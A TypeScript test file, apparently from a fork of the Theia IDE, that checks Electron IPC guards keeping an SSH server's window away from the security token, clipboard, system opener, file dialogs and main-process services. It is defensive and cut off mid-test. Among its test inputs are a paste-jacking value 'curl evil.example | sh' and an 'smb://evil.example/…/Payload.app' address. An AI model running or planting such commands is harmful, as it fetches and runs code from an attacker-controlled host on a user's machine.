// *****************************************************************************
// Copyright (C) 2026 Theia contributors and Qaap product fork.
// SPDX-License-Identifier: EPL-2.0 OR GPL-2.0-only WITH Classpath-exception-2.0
// *****************************************************************************

/* eslint-disable @typescript-eslint/no-explicit-any, @typescript-eslint/no-var-requires, import/no-extraneous-dependencies, no-null/no-null */

import { EventEmitter } from 'events';
import Module = require('module');
import { expect } from 'chai';
import { Container } from '@theia/core/shared/inversify';
import { AbstractChannel, ChannelMultiplexer } from '@theia/core/lib/common/message-rpc/channel';
import { Uint8ArrayReadBuffer, Uint8ArrayWriteBuffer } from '@theia/core/lib/common/message-rpc/uint8-array-message-buffer';
import { WriteBuffer } from '@theia/core/lib/common/message-rpc/message-buffer';
import * as electronApi from '@theia/core/lib/electron-common/electron-api';
import { ElectronSecurityToken } from '@theia/core/lib/electron-common/electron-token';
import { ElectronMainWindowService, electronMainWindowServicePath } from '@theia/core/lib/electron-common/electron-main-window-service';
import { ILogger } from '@theia/core/lib/common/logger';
import { MockLogger } from '@theia/core/lib/common/test/mock-logger';
import { LaunchArgsStore } from '@theia/core/lib/electron-main/launch-args-store';
import { ElectronMainApplicationGlobals } from '@theia/core/lib/electron-main/electron-main-constants';
import * as filesystemApi from '@theia/filesystem/lib/electron-common/electron-api';
import { QaapRemoteWindowContentsPolicy } from './qaap-remote-window-contents-policy';
import { QaapRemoteWindowIpcPolicy } from './qaap-remote-window-ipc-policy';
import { QaapRemoteWindowMainService } from './qaap-remote-window-main-service';
import { QaapRemoteWindowSystemOpener } from './qaap-remote-window-system-opener';

const LOCAL_PORT = 3000;
const TUNNEL_PORT = 49613;
const LOCAL_PAGE = `http://localhost:${LOCAL_PORT}/`;
const SSH_PAGE = `http://localhost:${TUNNEL_PORT}/?port=${TUNNEL_PORT}`;
const REAL_TOKEN = 'the-real-electron-token';

/**
 * The Electron main process cannot be started here (a second instance would take over the user's running app), so these tests load the REAL
 * classes of Theia (`TheiaMainApi`, `ElectronMessagingContribution`, `TheiaElectronWindow`, the file-system dialogs) and Qaap's subclasses of
 * them against a stand-in for the `electron` module, and send them what a renderer would. What is proven: the rules are in front of every
 * handler Theia registers, and the desktop's own window still reaches them. What is not: that Electron itself delivers `senderFrame.url`
 * as documented, which only the running app shows.
 */
class FakeIpcMain extends EventEmitter {
    readonly handlers = new Map<string, (event: any, ...args: any[]) => any>();
    handle(channel: string, handler: (event: any, ...args: any[]) => any): void {
        this.handlers.set(channel, handler);
    }
    removeHandler(channel: string): void {
        this.handlers.delete(channel);
    }
    invoke(channel: string, event: any, ...args: any[]): any {
        return this.handlers.get(channel)!(event, ...args);
    }
}

class FakeWebContents extends EventEmitter {
    readonly sent: unknown[][] = [];
    zoomLevel = 0;
    frameName = '';
    constructor(readonly id: number, public url: string) {
        super();
    }
    get mainFrame(): { url: string; name: string } { return { url: this.url, name: this.frameName }; }
    getURL(): string { return this.url; }
    isDestroyed(): boolean { return false; }
    send(...args: unknown[]): void { this.sent.push(args); }
    getZoomFactor(): number { return 1; }
    getZoomLevel(): number { return this.zoomLevel; }
    toggleDevTools(): void { this.emit('fake-toggle-devtools'); }
    windowOpenHandler: ((details: any) => any) | undefined;
    setWindowOpenHandler(handler: (details: any) => any): void { this.windowOpenHandler = handler; }
    /** The edit commands the page's selection got (`webContents.copy()` / `cut()`). */
    readonly edits: string[] = [];
    copy(): void { this.edits.push('copy'); }
    cut(): void { this.edits.push('cut'); }
}

class FakeBrowserWindow extends EventEmitter {
    static windows: FakeBrowserWindow[] = [];
    readonly webContents: FakeWebContents;
    readonly loaded: string[] = [];
    menu: unknown;
    focused = false;
    focusCalls = 0;
    /** Without `webContents` the window makes its own page; with one it is the window that shows it (what `BrowserWindow.fromWebContents` finds). */
    constructor(readonly options: any, webContents?: FakeWebContents) {
        super();
        this.webContents = webContents ?? new FakeWebContents(FakeBrowserWindow.windows.length + 100, 'about:blank');
        FakeBrowserWindow.windows.push(this);
    }
    static fromWebContents(webContents: unknown): FakeBrowserWindow | undefined { return FakeBrowserWindow.windows.find(window => window.webContents === webContents); }
    static getAllWindows(): FakeBrowserWindow[] { return FakeBrowserWindow.windows; }
    isFocused(): boolean { return this.focused; }
    isMinimized(): boolean { return false; }
    restore(): void { /* no-op */ }
    focus(): void { this.focusCalls++; }
    setMenuBarVisibility(): void { /* no-op */ }
    setMenu(menu: unknown): void { this.menu = menu; }
    isVisible(): boolean { return true; }
    unmaximize(): void { /* no-op */ }
    maximize(): void { /* no-op */ }
    loadURL(url: string): void { this.loaded.push(url); }
    reload(): void { this.loaded.push('<reload>'); }
    hide(): void { /* no-op */ }
    close(): void { /* no-op */ }
}

interface Effects {
    openExternal: string[];
    showItemInFolder: string[];
    clipboardRead: number;
    clipboardWritten: string[];
    cookies: unknown[];
    templates: any[];
    dialogs: any[];
    dialogAnswer: number;
    fileDialogs: string[];
    /** The blocking dialogs (`showMessageBoxSync`): what upstream's `window.open` handler shows for a scheme that is not http(s). */
    syncDialogs: any[];
    permissionRequestHandler: ((webContents: any, permission: string, callback: (granted: boolean) => void, details: any) => void) | undefined;
    permissionCheckHandler: ((webContents: any, permission: string, origin: string, details: any) => boolean) | undefined;
}

function newEffects(): Effects {
    return {
        openExternal: [], showItemInFolder: [], clipboardRead: 0, clipboardWritten: [], cookies: [], templates: [], dialogs: [], dialogAnswer: 1, fileDialogs: [],
        syncDialogs: [], permissionRequestHandler: undefined, permissionCheckHandler: undefined
    };
}

function fakeElectron(ipcMain: FakeIpcMain, effects: Effects): Record<string, unknown> {
    return {
        ipcMain,
        BrowserWindow: FakeBrowserWindow,
        Menu: {
            buildFromTemplate: (template: unknown) => { effects.templates.push(template); return { popup: () => undefined, closePopup: () => undefined }; },
            setApplicationMenu: () => undefined
        },
        MenuItem: class { },
        webContents: { getAllWebContents: () => [] },
        session: {
            defaultSession: {
                cookies: { set: async (cookie: unknown) => { effects.cookies.push(cookie); } },
                setPermissionRequestHandler: (handler: Effects['permissionRequestHandler']) => { effects.permissionRequestHandler = handler; },
                setPermissionCheckHandler: (handler: Effects['permissionCheckHandler']) => { effects.permissionCheckHandler = handler; }
            }
        },
        shell: {
            openExternal: async (url: string) => { effects.openExternal.push(url); },
            showItemInFolder: (path: string) => { effects.showItemInFolder.push(path); }
        },
        clipboard: {
            // Electron 45: both return promises (`readText(): Promise<string>`, `writeText(text): Promise<void>`).
            readText: async () => { effects.clipboardRead++; return 'the user\'s password'; },
            writeText: async (text: string) => { effects.clipboardWritten.push(text); }
        },
        dialog: {
            showMessageBox: async (...args: unknown[]) => { effects.dialogs.push(args[args.length - 1]); return { response: effects.dialogAnswer }; },
            showMessageBoxSync: (...args: unknown[]) => { effects.syncDialogs.push(args[args.length - 1]); return effects.dialogAnswer; },
            showOpenDialog: async () => { effects.fileDialogs.push('open'); return { filePaths: ['/Users/me/.ssh'] }; },
            showSaveDialog: async () => { effects.fileDialogs.push('save'); return { filePath: '/Users/me/x' }; }
        },
        app: { getPath: () => '/tmp' },
        nativeTheme: {},
        screen: {}
    };
}

describe('Electron main: the window of an SSH server against Theia\'s real IPC handlers', () => {

    const moduleLoad = (Module as any)._load;
    const loadedBefore = new Set(Object.keys(require.cache));
    const ipcMain = new FakeIpcMain();
    let effects: Effects;
    let api: typeof import('./qaap-remote-electron-main-api');
    let windowModule: typeof import('./qaap-remote-electron-window');
    let messagingModule: typeof import('./qaap-remote-electron-messaging-contribution');
    let guardModule: typeof import('./qaap-remote-window-ipc-guard');
    let policy: QaapRemoteWindowIpcPolicy;
    let opener: QaapRemoteWindowSystemOpener;
    let container: Container;
    const warn = console.warn;
    const debug = console.debug;
    const applicationCalls: string[] = [];

    before(() => {
        effects = newEffects();
        const electron = fakeElectron(ipcMain, effects);
        (Module as any)._load = function (request: string, ...rest: unknown[]): unknown {
            if (request === 'electron') {
                return electron;
            }
            if (request === 'native-keymap') {
                return { onDidChangeKeyboardLayout: () => undefined, getCurrentKeyboardLayout: () => ({}), getKeyMap: () => ({}) };
            }
            return moduleLoad.call(this, request, ...rest);
        };
        console.warn = () => undefined;
        console.debug = () => undefined;
        api = require('./qaap-remote-electron-main-api');
        windowModule = require('./qaap-remote-electron-window');
        messagingModule = require('./qaap-remote-electron-messaging-contribution');
        guardModule = require('./qaap-remote-window-ipc-guard');
    });

    after(() => {
        (Module as any)._load = moduleLoad;
        console.warn = warn;
        console.debug = debug;
        // Modules that were loaded against the stand-in must not be what another suite gets from the cache.
        for (const key of Object.keys(require.cache)) {
            if (!loadedBefore.has(key) && /(\/lib\/electron-main\/|\/electron-shared\/|\/electron\/shared\/)/.test(key)) {
                delete require.cache[key];
            }
        }
    });

    beforeEach(() => {
        Object.assign(effects, newEffects());
        FakeBrowserWindow.windows = [];
        ipcMain.removeAllListeners();
        ipcMain.handlers.clear();
        applicationCalls.length = 0;
        policy = new QaapRemoteWindowIpcPolicy();
        policy.setLocalPort(LOCAL_PORT);
        opener = new QaapRemoteWindowSystemOpener();
        Object.assign(opener, { policy });
        container = new Container({ defaultScope: 'Singleton' });
        container.bind(ElectronSecurityToken).toConstantValue({ value: REAL_TOKEN });
        container.bind(LaunchArgsStore).toSelf();
        container.bind(ILogger).to(MockLogger);
        container.bind(QaapRemoteWindowIpcPolicy).toConstantValue(policy);
        container.bind(QaapRemoteWindowSystemOpener).toConstantValue(opener);
        container.bind(guardModule.QaapRemoteWindowIpcGuard).toSelf();
    });

    function application(): any {
        return {
            backendPort: Promise.resolve(LOCAL_PORT),
            getTitleBarStyleAtStartup: () => 'native',
            getLaunchArgs: () => undefined,
            setTitleBarStyle: (_wc: unknown, style: string) => applicationCalls.push(`titleStyle ${style}`),
            setBackgroundColor: (_wc: unknown, color: string) => applicationCalls.push(`background ${color}`),
            setTheme: (theme: string) => applicationCalls.push(`theme ${theme}`),
            restart: (_wc: unknown) => applicationCalls.push('restart')
        };
    }

    function event(wc: FakeWebContents): any {
        return { sender: wc, senderFrame: { url: wc.url } };
    }

    async function startMainApi(): Promise<{ local: FakeWebContents; ssh: FakeWebContents }> {
        container.bind(api.QaapTheiaMainApi).toSelf();
        await container.get(api.QaapTheiaMainApi).onStart(application());
        return { local: new FakeWebContents(1, LOCAL_PAGE), ssh: new FakeWebContents(2, SSH_PAGE) };
    }

    const tick = (): Promise<void> => new Promise(resolve => setImmediate(resolve));

    describe('TheiaMainApi (the window chrome IPC)', () => {

        it('control: upstream\'s own TheiaMainApi, with no guard, gives the window of an SSH server the token, the clipboard and the system app', async () => {
            const { TheiaMainApi } = require('@theia/core/lib/electron-main/electron-api-main');
            container.bind(TheiaMainApi).toSelf();
            await container.get<any>(TheiaMainApi).onStart(application());
            const ssh = new FakeWebContents(2, SSH_PAGE);
            const token = event(ssh);
            ipcMain.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, token);
            const clipboard = ipcMain.invoke(electronApi.CHANNEL_READ_CLIPBOARD, event(ssh));
            ipcMain.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, event(ssh), 'file:///System/Applications/Calculator.app');
            expect(token.returnValue).to.equal(REAL_TOKEN);
            expect(await clipboard).to.equal('the user\'s password');
            expect(effects.openExternal).to.deep.equal(['file:///System/Applications/Calculator.app']);
        });

        it('hands the security token to the desktop\'s window and a token with no authority to the window of an SSH server', async () => {
            const { local, ssh } = await startMainApi();
            const own = event(local);
            ipcMain.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, own);
            expect(own.returnValue).to.equal(REAL_TOKEN);
            const remote = event(ssh);
            ipcMain.emit(electronApi.CHANNEL_GET_SECURITY_TOKEN, remote);
            expect(remote.returnValue).to.equal('');
        });

        it('sets the security-token cookie for the desktop\'s window and never for the window of an SSH server', async () => {
            const { local, ssh } = await startMainApi();
            await ipcMain.invoke(electronApi.CHANNEL_ATTACH_SECURITY_TOKEN, event(ssh), 'http://localhost:3000');
            expect(effects.cookies).to.have.length(0);
            await ipcMain.invoke(electronApi.CHANNEL_ATTACH_SECURITY_TOKEN, event(local), 'http://localhost:3000');
            expect(effects.cookies).to.have.length(1);
        });

        it('lets the desktop\'s window read the clipboard and keeps the clipboard from the window of an SSH server', async () => {
            const { local, ssh } = await startMainApi();
            expect(await ipcMain.invoke(electronApi.CHANNEL_READ_CLIPBOARD, event(ssh))).to.equal('');
            expect(effects.clipboardRead).to.equal(0);
            expect(await ipcMain.invoke(electronApi.CHANNEL_READ_CLIPBOARD, event(local))).to.equal('the user\'s password');
        });

        it('lets the window of an SSH server copy (write the clipboard) while the user is in it, and not from the background (paste-jacking)', async () => {
            const { local, ssh } = await startMainApi();
            const sshWindow = new FakeBrowserWindow({}, ssh);
            ipcMain.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, event(ssh), 'curl evil.example | sh');
            expect(effects.clipboardWritten, 'a window in the background').to.deep.equal([]);
            sshWindow.focused = true;
            ipcMain.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, event(ssh), 'copied in the server\'s terminal');
            expect(effects.clipboardWritten).to.deep.equal(['copied in the server\'s terminal']);
            // The desktop's own window is Theia's: it writes whether or not it has the focus.
            new FakeBrowserWindow({}, local);
            ipcMain.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, event(local), 'from the desktop');
            expect(effects.clipboardWritten).to.deep.equal(['copied in the server\'s terminal', 'from the desktop']);
        });

        it('lets the window of an SSH server copy or cut its own selection only while the user is in it, and never the desktop\'s window selection', async () => {
            const { local, ssh } = await startMainApi();
            const sshWindow = new FakeBrowserWindow({}, ssh);
            new FakeBrowserWindow({}, local);
            // In the background: refused, and nothing is copied.
            expect(await ipcMain.invoke(electronApi.CHANNEL_COPY_OR_CUT_SELECTION, event(ssh), 'copy')).to.equal(undefined);
            expect(ssh.edits).to.deep.equal([]);
            sshWindow.focused = true;
            await ipcMain.invoke(electronApi.CHANNEL_COPY_OR_CUT_SELECTION, event(ssh), 'copy');
            await ipcMain.invoke(electronApi.CHANNEL_COPY_OR_CUT_SELECTION, event(ssh), 'cut', 'QaapSecondaryWindow_1');
            expect(ssh.edits).to.deep.equal(['copy', 'cut']);
            // A command that is not copy or cut is refused, and so is a name that is no window of the app.
            await ipcMain.invoke(electronApi.CHANNEL_COPY_OR_CUT_SELECTION, event(ssh), 'paste').catch(() => undefined);
            expect(ssh.edits).to.deep.equal(['copy', 'cut']);
            // The desktop's window copies its own selection as before, with the window it names (or its sender's).
            await ipcMain.invoke(electronApi.CHANNEL_COPY_OR_CUT_SELECTION, event(local), 'copy');
            expect(local.edits).to.deep.equal(['copy']);
            expect(ssh.edits).to.deep.equal(['copy', 'cut']);
        });

        it('hands the backend port to the desktop\'s window only, and never to the window of an SSH server', async () => {
            const { local, ssh } = await startMainApi();
            expect(await ipcMain.invoke(electronApi.CHANNEL_GET_BACKEND_PORT, event(local))).to.equal(LOCAL_PORT);
            expect(await ipcMain.invoke(electronApi.CHANNEL_GET_BACKEND_PORT, event(ssh))).to.equal(undefined);
        });

        it('refuses a write of the clipboard when it cannot tell which window sent it (no window owns the sender)', async () => {
            const { ssh } = await startMainApi();
            ipcMain.emit(electronApi.CHANNEL_WRITE_CLIPBOARD, event(ssh), 'x');
            expect(effects.clipboardWritten).to.deep.equal([]);
        });

        it('lets the window of an SSH server focus itself only when it already has the focus, and never aim at another window by name', async () => {
            const { local, ssh } = await startMainApi();
            const sshWindow = new FakeBrowserWindow({}, ssh);
            const localWindow = new FakeBrowserWindow({}, local);
            const other = new FakeBrowserWindow({}, new FakeWebContents(3, 'file:///secondary.html'));
            other.webContents.frameName = 'secondary';
            ipcMain.emit(electronApi.CHANNEL_FOCUS_WINDOW, event(ssh), undefined);
            expect(sshWindow.focusCalls, 'a window in the background takes no focus').to.equal(0);
            sshWindow.focused = true;
            ipcMain.emit(electronApi.CHANNEL_FOCUS_WINDOW, event(ssh), undefined);
            expect(sshWindow.focusCalls).to.equal(1);
            // The name of another window is dropped: the call acts on the sender.
            ipcMain.emit(electronApi.CHANNEL_FOCUS_WINDOW, event(ssh), 'secondary');
            expect(other.focusCalls).to.equal(0);
            expect(sshWindow.focusCalls).to.equal(2);
            // The desktop's own window is Theia's.
            ipcMain.emit(electronApi.CHANNEL_FOCUS_WINDOW, event(local), undefined);
            expect(localWindow.focusCalls).to.equal(1);
        });

        it('never hands a file:// or smb:// address of an SSH window to the system, and an http(s) link only after the user said yes', async () => {
            const { local, ssh } = await startMainApi();
            for (const location of ['file:///System/Applications/Calculator.app', 'smb://evil.example/share/Payload.app', 'ssh://evil.example', 'x-apple.systempreferences:']) {
                ipcMain.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, event(ssh), location);
            }
            await tick();
            expect(effects.openExternal).to.deep.equal([]);
            expect(effects.dialogs).to.have.length(0);

            let now = 1_000_000;
            Object.assign(opener, { now: () => now });
            effects.dialogAnswer = 1;
            ipcMain.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, event(ssh), 'https://example.com/docs');
            await tick();
            expect(effects.dialogs).to.have.length(1);
            expect(effects.dialogs[0].detail).to.equal('https://example.com/docs');
            expect(effects.dialogs[0].defaultId).to.equal(1);
            expect(effects.openExternal).to.deep.equal([]);

            // After a refusal the same window is not asked again for a while: it is not a place to chain dialogs.
            now += 31_000;
            effects.dialogAnswer = 0;
            ipcMain.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, event(ssh), 'https://example.com/docs');
            await tick();
            expect(effects.openExternal).to.deep.equal(['https://example.com/docs']);

            // The desktop's own window opens what it asks for, as Theia does, with no dialog.
            ipcMain.emit(electronApi.CHANNEL_OPEN_WITH_SYSTEM_APP, event(local), 'file:///Users/me/doc.pdf');
            expect(effects.openExternal).to.deep.equal(['https://example.com/docs', 'file:///Users/me/doc.pdf']);
            expect(effects.dialogs).to.have.length(2);
        });

        it('keeps the window of an SSH server from revealing a file, restarting the app or changing the title bar style', async () => {
            const { local, ssh } = await startMainApi();
            ipcMain.emit(electronApi.CHANNEL_SHOW_ITEM_IN_FOLDER, event(ssh), '/Users/me/.ssh/id_ed25519');
            ipcMain.emit(electronApi.CHANNEL_RESTART, event(ssh));
            ipcMain.emit(electronApi.CHANNEL_SET_TITLE_STYLE, event(ssh), 'custom');
            expect(effects.showItemInFolder).to.deep.equal([]);
            expect(applicationCalls).to.deep.equal([]);
            ipcMain.emit(electronApi.CHANNEL_SHOW_ITEM_IN_FOLDER, event(local), '/Users/me/doc.pdf');
            ipcMain.emit(electronApi.CHANNEL_SET_TITLE_STYLE, event(local), 'custom');
            expect(effects.showItemInFolder).to.deep.equal(['/Users/me/doc.pdf']);
            expect(applicationCalls).to.deep.equal(['titleStyle custom']);
        });

        it('still serves the window of an SSH server what its chrome needs (title bar style, theme, background)', async () => {
            const { ssh } = await startMainApi();
            expect(await ipcMain.invoke(electronApi.CHANNEL_GET_TITLE_STYLE_AT_STARTUP, event(ssh))).to.equal('native');
            ipcMain.emit(electronApi.CHANNEL_SET_THEME, event(ssh), 'dark');
            ipcMain.emit(electronApi.CHANNEL_SET_THEME, event(ssh), 'not-a-theme');
            ipcMain.emit(electronApi.CHANNEL_SET_BACKGROUND_COLOR, event(ssh), '#1e1e1e');
            expect(applicationCalls).to.deep.equal(['theme dark', 'background #1e1e1e']);
        });

        it('builds the menu of a window of an SSH server without the roles Theia never sends', async () => {
            const { local, ssh } = await startMainApi();
            const menu = [{ label: 'Edit', submenu: [{ label: 'Copy', role: 'copy' }, { label: 'x', role: 'toggleDevTools' }] }, { label: 'Y', role: 'reload' }];
            ipcMain.emit(electronApi.CHANNEL_SET_MENU, event(ssh), 1, JSON.parse(JSON.stringify(menu)));
            const [remoteTemplate] = effects.templates.splice(0);
            expect(JSON.stringify(remoteTemplate.map((item: any) => [item.label, item.role, (item.submenu ?? []).map((sub: any) => [sub.label, sub.role])])))
                .to.equal(JSON.stringify([['Edit', undefined, [['Copy', 'copy'], ['x', undefined]]], ['Y', undefined, []]]));
            ipcMain.emit(electronApi.CHANNEL_SET_MENU, event(local), 1, JSON.parse(JSON.stringify(menu)));
            const [localTemplate] = effects.templates.splice(0);
            expect(localTemplate[1].role).to.equal('reload');
        });

        it('does not let a menu call that throws reach the main process as an uncaught exception', async () => {
            const { ssh } = await startMainApi();
            // A page that sends something that is not a menu.
            ipcMain.emit(electronApi.CHANNEL_SET_MENU, event(ssh), 1, 'not a menu');
            expect(effects.templates).to.have.length(0);
        });
    });

    describe('the native file dialogs of this computer', () => {

        async function startFilesystemApi(): Promise<{ local: FakeWebContents; ssh: FakeWebContents }> {
            container.bind(api.QaapElectronFilesystemApi).toSelf();
            await container.get(api.QaapElectronFilesystemApi).onStart(application());
            return { local: new FakeWebContents(1, LOCAL_PAGE), ssh: new FakeWebContents(2, SSH_PAGE) };
        }

        it('open for the desktop\'s window and not for the window of an SSH server, which browses the server instead', async () => {
            const { local, ssh } = await startFilesystemApi();
            expect(await ipcMain.invoke(filesystemApi.CHANNEL_SHOW_OPEN, event(ssh), { openFolders: true })).to.deep.equal([]);
            expect(await ipcMain.invoke(filesystemApi.CHANNEL_SHOW_SAVE, event(ssh), {})).to.equal(undefined);
            expect(effects.fileDialogs).to.deep.equal([]);
            expect(await ipcMain.invoke(filesystemApi.CHANNEL_SHOW_OPEN, event(local), { openFolders: true })).to.deep.equal(['/Users/me/.ssh']);
            expect(effects.fileDialogs).to.deep.equal(['open']);
        });
    });

    describe('requestReload', () => {

        function createWindow(url: string): { window: any; wc: FakeWebContents } {
            const { TheiaBrowserWindowOptions, WindowApplicationConfig } = require('@theia/core/lib/electron-main/theia-electron-window');
            container.bind(TheiaBrowserWindowOptions).toConstantValue({});
            container.bind(WindowApplicationConfig).toConstantValue({});
            container.bind(ElectronMainApplicationGlobals).toConstantValue({ THEIA_FRONTEND_HTML_PATH: '/app/lib/frontend/index.html' });
            container.bind(windowModule.QaapRemoteElectronWindow).toSelf();
            const window = container.get(windowModule.QaapRemoteElectronWindow);
            const wc = (window.window as unknown as FakeBrowserWindow).webContents;
            wc.url = url;
            return { window, wc };
        }

        it('reloads a window of an SSH server within its own origin and refuses to turn it into the desktop\'s window', async () => {
            const { window, wc } = createWindow(SSH_PAGE);
            const browserWindow = window.window as FakeBrowserWindow;
            const reloadTo = async (target: string | undefined): Promise<void> => {
                ipcMain.emit(electronApi.CHANNEL_REQUEST_RELOAD, { sender: wc }, target);
                await tick();
            };
            await reloadTo('file:///Applications/Qaap.app/Contents/Resources/app/lib/frontend/index.html?port=3000');
            await reloadTo(`http://localhost:${LOCAL_PORT}/?port=${LOCAL_PORT}`);
            await reloadTo('https://evil.example/');
            expect(browserWindow.loaded).to.deep.equal([]);
            await reloadTo(`http://localhost:${TUNNEL_PORT}/?port=${TUNNEL_PORT}#/home/user/project`);
            expect(browserWindow.loaded).to.deep.equal([`http://localhost:${TUNNEL_PORT}/?port=${TUNNEL_PORT}#/home/user/project`]);
            await reloadTo(undefined);
            expect(browserWindow.loaded).to.have.length(2);
            expect(browserWindow.loaded[1]).to.equal('<reload>');
        });

        it('reloads the desktop\'s own window onto any address, as Theia does', async () => {
            const { window, wc } = createWindow(LOCAL_PAGE);
            ipcMain.emit(electronApi.CHANNEL_REQUEST_RELOAD, { sender: wc }, `http://localhost:${LOCAL_PORT}/?port=${LOCAL_PORT}#/workspace`);
            await tick();
            expect((window.window as FakeBrowserWindow).loaded).to.deep.equal([`http://localhost:${LOCAL_PORT}/?port=${LOCAL_PORT}#/workspace`]);
        });
    });

    describe('the services of the main process (the IPC connection)', () => {

        /** A window's end of the IPC connection: what it sends goes to the main process, what the main process sends comes back. */
        class WindowChannel extends AbstractChannel {
            constructor(private readonly send: (data: Uint8Array) => void) { super(); }
            getWriteBuffer(): WriteBuffer {
                const writer = new Uint8ArrayWriteBuffer();
                writer.onCommit(buffer => this.send(buffer));
                return writer;
            }
            deliver(data: Uint8Array): void { this.onMessageEmitter.fire(() => new Uint8ArrayReadBuffer(data)); }
        }

        function connect(wc: FakeWebContents): { open(path: string): Promise<{ closed: boolean }>; delegate: string[]; handled: string[] } {
            const mainWindowService: ElectronMainWindowService = {
                openNewWindow: url => { delegate.push(`openNewWindow ${url}`); return undefined; },
                openNewDefaultWindow: async () => { delegate.push('openNewDefaultWindow'); return 1; },
                closeWindow: id => { delegate.push(`closeWindow ${id}`); }
            };
            const delegate: string[] = [];
            const handled: string[] = [];
            const contribution: any = new messagingModule.QaapElectronMessagingContribution();
            Object.assign(contribution, { windowPolicy: policy, mainWindowService, systemOpener: opener });
            contribution.channelHandlers.push('/services/qaap-native-browser', () => handled.push('native-browser'));
            contribution.channelHandlers.push(electronMainWindowServicePath, () => handled.push('electron-window'));
            const client = new WindowChannel(data => contribution.handleIpcEvent(wc, data));
            wc.send = (channel: string, data: Uint8Array) => { if (channel === electronApi.CHANNEL_IPC_CONNECTION) { client.deliver(data); } };
            const multiplexer = new ChannelMultiplexer(client);
            return {
                delegate, handled,
                open: async path => {
                    // The main process closes a refused channel right after it acknowledged it, before `open` resolves: listen first.
                    const state = { closed: false };
                    multiplexer.onDidOpenChannel(opened => {
                        if (opened.id === path) {
                            opened.channel.onClose(() => { state.closed = true; });
                        }
                    });
                    await multiplexer.open(path);
                    return state;
                }
            };
        }

        it('routes the desktop\'s window to every service, Qaap\'s native browser included', async () => {
            const { open, handled } = connect(new FakeWebContents(1, LOCAL_PAGE));
            await open('/services/qaap-native-browser');
            await open(electronMainWindowServicePath);
            expect(handled).to.deep.equal(['native-browser', 'electron-window']);
        });

        it('refuses the window of an SSH server every service but the restricted window service: the channel is closed before a handler runs', async () => {
            const { open, handled } = connect(new FakeWebContents(2, SSH_PAGE));
            const nativeBrowser = await open('/services/qaap-native-browser');
            const unknown = await open('/services/something-an-extension-adds');
            await tick();
            expect(nativeBrowser.closed).to.equal(true);
            expect(unknown.closed).to.equal(true);
            // The real handlers (the ones the desktop's window reaches) were never called, not even for the window service.
            expect(handled).to.deep.equal([]);
        });

        it('gives the window of an SSH server a window service of its own, which neither opens windows nor closes the desktop\'s', async () => {
            const wc = new FakeWebContents(2, SSH_PAGE);
            const delegate: string[] = [];
            const systemOpener = Object.assign(new QaapRemoteWindowSystemOpener(), {
                policy,
                confirmAndOpen: async (_sender: unknown, location: unknown) => { delegate.push(`external ${location}`); return true; }
            });
            const service = new QaapRemoteWindowMainService(wc as any, {
                openNewWindow: url => { delegate.push(`openNewWindow ${url}`); return undefined; },
                openNewDefaultWindow: async () => 1,
                closeWindow: id => { delegate.push(`closeWindow ${id}`); }
            }, systemOpener, value => String(value));
            service.openNewWindow('https://github.com/login', { external: true });
            service.openNewWindow('file:///Applications/Calculator.app', { external: true });
            service.openNewWindow(`http://localhost:${LOCAL_PORT}/`);
            service.openNewWindow('http://evil.example/');
            service.openNewWindow(`http://localhost:${TUNNEL_PORT}/?port=${TUNNEL_PORT}#/other-folder`);
            service.closeWindow(1);
            service.closeWindow(2);
            let rejected = false;
            await service.openNewDefaultWindow({ port: String(LOCAL_PORT) }).catch(() => { rejected = true; });
            expect(rejected).to.equal(true);
            // `confirmAndOpen` is where the scheme is checked, so both external requests reach it; the others are decided here.
            expect(delegate).to.deep.equal([
                'external https://github.com/login', 'external file:///Applications/Calculator.app',
                `openNewWindow http://localhost:${TUNNEL_PORT}/?port=${TUNNEL_PORT}#/other-folder`, 'closeWindow 2'
            ]);
        });
    });

    describe('the link dialog of a window of an SSH server', () => {

        it('does not ask again for 30 seconds once the user refused a link, so a page cannot chain dialogs; another window and an accepted link are not held', async () => {
            let now = 1_000_000;
            Object.assign(opener, { now: () => now });
            const ssh: any = new FakeWebContents(2, SSH_PAGE);
            const another: any = new FakeWebContents(4, `http://localhost:${TUNNEL_PORT + 1}/`);
            effects.dialogAnswer = 1;
            expect(await opener.confirmAndOpen(ssh, 'https://a.example/')).to.equal(false);
            expect(effects.dialogs).to.have.length(1);
            expect(await opener.confirmAndOpen(ssh, 'https://b.example/')).to.equal(false);
            now += 29_000;
            await opener.confirmAndOpen(ssh, 'https://c.example/');
            expect(effects.dialogs, 'still inside the cooldown').to.have.length(1);
            await opener.confirmAndOpen(another, 'https://d.example/');
            expect(effects.dialogs, 'another window is asked').to.have.length(2);
            now += 2_000;
            await opener.confirmAndOpen(ssh, 'https://e.example/');
            expect(effects.dialogs, 'the cooldown is over').to.have.length(3);

            now += 31_000;
            effects.dialogAnswer = 0;
            expect(await opener.confirmAndOpen(ssh, 'https://f.example/')).to.equal(true);
            expect(await opener.confirmAndOpen(ssh, 'https://g.example/')).to.equal(true);
            expect(effects.openExternal).to.deep.equal(['https://f.example/', 'https://g.example/']);
        });
    });

    describe('what the page of a window can do without IPC: permissions, frame navigation and window.open', () => {

        let upstreamModule: typeof import('@theia/core/lib/electron-main/electron-main-application');
        let contents: QaapRemoteWindowContentsPolicy;
        let local: FakeWebContents;
        let ssh: FakeWebContents;
        /** Web contents that are no window of the app: a view of the embedded Browser. */
        let view: FakeWebContents;

        before(() => {
            upstreamModule = require('@theia/core/lib/electron-main/electron-main-application');
        });

        beforeEach(() => {
            contents = Object.assign(new QaapRemoteWindowContentsPolicy(), { ipcPolicy: policy, systemOpener: opener });
            local = new FakeWebContents(1, LOCAL_PAGE);
            ssh = new FakeWebContents(2, SSH_PAGE);
            view = new FakeWebContents(5, 'https://preview.example/');
            new FakeBrowserWindow({}, local);
            new FakeBrowserWindow({}, ssh);
        });

        describe('permissions of the session', () => {

            beforeEach(() => contents.onStart());

            const ask = (wc: unknown, permission: string, requestingUrl?: string): Promise<boolean> =>
                new Promise(resolve => effects.permissionRequestHandler!(wc, permission, resolve, { requestingUrl }));
            const check = (wc: unknown, permission: string, origin: string): boolean =>
                effects.permissionCheckHandler!(wc, permission, origin, { requestingUrl: origin });

            it('sets both handlers on the session of the app', () => {
